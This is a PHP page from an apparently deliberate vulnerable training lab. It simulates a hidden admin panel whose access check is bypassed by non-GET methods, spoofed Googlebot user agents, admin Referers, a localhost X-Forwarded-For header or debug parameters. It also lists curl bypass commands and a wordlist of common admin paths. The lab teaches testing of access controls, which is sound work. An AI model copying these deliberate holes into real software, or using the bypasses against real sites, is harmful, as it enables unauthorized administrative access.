<?php
// Simulate hidden admin panel discovery
$method = $_SERVER['REQUEST_METHOD'];
$userAgent = $_SERVER['HTTP_USER_AGENT'] ?? '';
$referer = $_SERVER['HTTP_REFERER'] ?? '';
$forwardedFor = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? '';

// Check various bypass methods
$granted = false;
$bypassMethod = '';

if ($method !== 'GET') {
    $granted = true;
    $bypassMethod = "HTTP Method: $method";
} elseif (stripos($userAgent, 'googlebot') !== false) {
    $granted = true;
    $bypassMethod = "User-Agent: Googlebot";
} elseif (stripos($referer, 'admin') !== false) {
    $granted = true;
    $bypassMethod = "Referer contains 'admin'";
} elseif ($forwardedFor === '127.0.0.1' || $forwardedFor === 'localhost') {
    $granted = true;
    $bypassMethod = "X-Forwarded-For: $forwardedFor";
} elseif (isset($_GET['debug']) || isset($_GET['admin']) || isset($_GET['test'])) {
    $granted = true;
    $bypassMethod = "Parameter: " . array_keys($_GET)[0];
}

if (!$granted) {
    header('HTTP/1.1 403 Forbidden');
    die('
    <!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
    <html>
    <head>
        <title>403 Forbidden</title>
        <style>body { font-family: Arial; text-align: center; padding: 50px; }</style>
    </head>
    <body>
        <h1>403 Forbidden</h1>
        <p>Admin access restricted to authorized personnel only.</p>
        <hr>
    </body>
    </html>
    ');
}

// Simulated admin panel
$adminFeatures = [
    'User Management' => ['View Users', 'Create User', 'Delete User', 'Reset Password'],
    'System Configuration' => ['Server Settings', 'Database Config', 'Security Settings', 'Backup Management'],
    'Content Management' => ['Pages', 'Posts', 'Media', 'Comments'],
    'Security' => ['Access Logs', 'Firewall Settings', 'IP Blacklist', 'Security Scan'],
    'Database' => ['SQL Console', 'Database Backup', 'Query Logs', 'User Permissions']
];
?>
<!DOCTYPE html>
<html>
<head>
    <title>Admin Panel Discovery - DVPS</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="../../style.css">

</head>
<body>
    <div class="container-lab">
        <div class="nav-breadcrumb">
            <a href="../../index.php">Dashboard</a> >
            <a href="../index.php?bypass=authorized">Unknown 403</a> >
            Admin Panel
        </div>

        <h1>⚡ Admin Panel Discovery</h1>

        <div class="vuln-type">
            <h3>🎯 Challenge: Discover and access the hidden admin panel</h3>
            <p><strong>Target URL:</strong> <code>/admin/</code></p>
            <p>The admin panel is protected with various security measures. Find a way to bypass them.</p>
        </div>

        <div class="result success">
            <h3>🏆 Admin Panel Access Granted!</h3>
            <p><strong>Bypass Method:</strong> <?= $bypassMethod ?></p>

            <div style="background: #1f2937; padding: 20px; border-radius: 10px; margin: 20px 0;">
                <h2 style="color: #10b981; margin-bottom: 20px;">🔧 Administrator Control Panel</h2>

                <div class="grid" style="grid-template-columns: repeat(auto-fit, minmax(250px, 1fr)); gap: 15px;">
                    <?php foreach ($adminFeatures as $category => $features): ?>
                        <div style="background: #374151; padding: 15px; border-radius: 8px;">
                            <h4 style="color: #60a5fa; margin-bottom: 10px;"><?= $category ?></h4>
                            <ul style="list-style: none; padding: 0;">
                                <?php foreach ($features as $feature): ?>
                                    <li style="padding: 5px 0; border-bottom: 1px solid #4b5563;">
                                        <span style="color: #d1d5db;">✅ <?= $feature ?></span>
                                    </li>
                                <?php endforeach; ?>
                            </ul>
                        </div>
                    <?php endforeach; ?>
                </div>
            </div>
        </div>

        <div class="vuln-type">
            <h4>🔧 Admin Panel Bypass Techniques:</h4>
            <div class="bypass-list">
                <ul>
                    <li><strong>HTTP Methods:</strong> POST, PUT, OPTIONS, HEAD instead of GET</li>
                    <li><strong>User-Agent Spoofing:</strong> Googlebot, Bingbot, other crawlers</li>
                    <li><strong>IP Spoofing:</strong> X-Forwarded-For, X-Real-IP, X-Originating-IP headers</li>
                    <li><strong>Referer Manipulation:</strong> Set Referer to internal/admin pages</li>
                    <li><strong>Parameter Testing:</strong> debug=true, admin=1, test=1, show=admin</li>
                    <li><strong>Path Variations:</strong> /admin/../admin/, /Admin/, /ADMIN/</li>
                </ul>
            </div>

            <h4>🚀 Try These curl Commands:</h4>
            <div class="code-block">
<pre>
# Method bypass
curl -X POST http://target.com/admin/
curl -X OPTIONS http://target.com/admin/
curl -X HEAD http://target.com/admin/

# User-Agent spoofing
curl -H "User-Agent: Googlebot" http://target.com/admin/
curl -H "User-Agent: Mozilla/5.0 (compatible; Bingbot/2.0)" http://target.com/admin/

# IP spoofing
curl -H "X-Forwarded-For: 127.0.0.1" http://target.com/admin/
curl -H "X-Real-IP: 192.168.1.1" http://target.com/admin/

# Referer manipulation
curl -H "Referer: http://target.com/admin/login" http://target.com/admin/
curl -H "Referer: http://localhost/admin" http://target.com/admin/

# Parameter testing
curl "http://target.com/admin/?debug=true"
curl "http://target.com/admin/?admin=1"
curl "http://target.com/admin/?test=1"
</pre>
            </div>
        </div>

        <div class="vuln-type">
            <h4>🎯 Common Admin Panel Paths:</h4>
            <div class="code-block">
<pre>
# Standard paths
/admin/                    /administrator/           /adminpanel/
/admin.php                /administrator.php        /admin/login/
/admin/login.php          /admin/index.php          /admin/dashboard/

# Framework-specific
/wp-admin/                /wp-login.php             # WordPress
/administrator/           /administrator/index.php  # Joomla
/admin/login/             /admin/                   # Drupal
/user/login/              /admin/config             # Various

# Custom/obscure
/control/                 /manager/                 /webadmin/
/sysadmin/                /root/                    /superadmin/
/backend/                 /console/                 /cp/
/panel/                   /dashboard/               /system/
</pre>
            </div>
        </div>
    </div>
</body>
</html>
